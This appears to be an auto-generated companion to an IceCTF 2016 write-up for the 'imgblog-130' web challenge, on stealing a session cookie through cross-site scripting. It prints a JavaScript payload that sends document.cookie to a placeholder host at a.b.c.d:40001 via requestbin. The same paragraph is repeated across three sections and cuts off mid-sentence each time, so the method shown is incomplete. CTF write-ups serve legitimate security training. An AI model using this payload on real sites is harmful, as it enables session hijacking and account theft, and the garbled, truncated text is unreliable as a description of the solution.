# IceCTF-2016 : imgblog-130

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8296F741285D9BFD`
> Repository: ctfs/write-ups-2016
> Original path: icectf-2016/web/imgblog-130/readme.md
> Source: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/icectf-2016/web/imgblog-130/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** IceCTF 2016
**Difficulty:** 

## Description

The description indicates the victim's machine is the intended target. From there, we can assume it has something to do with the backend / server portion of the challenge. After some looking around, the session cookie turns out to be the one vector really open to attack. To collect the cookie, use a website to collect the request like requestbin, and paste the following HTML tag into the DOM, so the browser executes it, and sends your cookeis to the requestbin server: image=new Image();image.src='http://a.b.c.d:40001/?'+document.cookie;. Next, find a request sender like hurl.it and send a POST request to /upload (you can find that by tracing an upload) with HTTP/1.1, the host imgblog.vuln.ic

## Concept

The description indicates the victim's machine is the intended target. From there, we can assume it has something to do with the backend / server portion of the challenge. After some looking around, the session cookie turns out to be the one vector really open to attack. To collect the cookie, use a website to collect the request like requestbin, and paste the following HTML tag into the DOM, so the browser executes it, and sends your cookeis to the requestbin server: image=new Image();image.src='http://a.b.c.d:40001/?'+document.cookie;. Next, find a request sender like hurl.it and send a POST request to /upload (you can find that by tracing an upload) with HTTP/1.1, the host imgblog.vuln.ic

## Objective

Reproduce the documented solution for IceCTF-2016 : imgblog-130 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup

## Phases

### analysis: Writeup

The description indicates the victim's machine is the intended target. From there, we can assume it has something to do with the backend / server portion of the challenge. After some looking around, the session cookie turns out to be the one vector really open to attack. To collect the cookie, use a website to collect the request like requestbin, and paste the following HTML tag into the DOM, so the browser executes it, and sends your cookeis to the requestbin server: image=new Image();image.src

## Source

- Repository: `ctfs/write-ups-2016`
- Path: `icectf-2016/web/imgblog-130/readme.md`
- Commit: `c7fa308d7bec1c276edaed93905e8605ed199aaf`
- URL: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/icectf-2016/web/imgblog-130/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
